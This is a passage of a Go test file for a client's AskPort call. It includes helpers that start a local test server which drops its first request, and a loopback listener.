				client := serverclient.Client{BaseURL: wire.BaseURL(1), HTTP: &http.Client{Transport: transport}}

				for range 100 {
					if got := client.AskPort(t.Context()); got != tt.want {
						t.Fatalf("AskPort() = %+v, want %+v", got, tt.want)
					}
				}
			})
		})
	}
}

// hangUpOnce starts a server that hangs up on its first request without a byte,
// and answers each later one with body.
func hangUpOnce(t *testing.T, body string) string {
	t.Helper()
	var asked atomic.Bool
	return startServer(t, http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
		if asked.CompareAndSwap(false, true) {
			panic(http.ErrAbortHandler)
		}
		_, _ = io.WriteString(w, body)
	}))
}

func at(url string) func(*testing.T) (context.Context, string) {
	return func(t *testing.T) (context.Context, string) {
		t.Helper()
		return t.Context(), url
	}
}

func listen(t *testing.T) net.Listener {
	t.Helper()
	listener, err := (&net.ListenConfig{}).Listen(t.Context(), "tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = listener.Close() })
	return listener
}
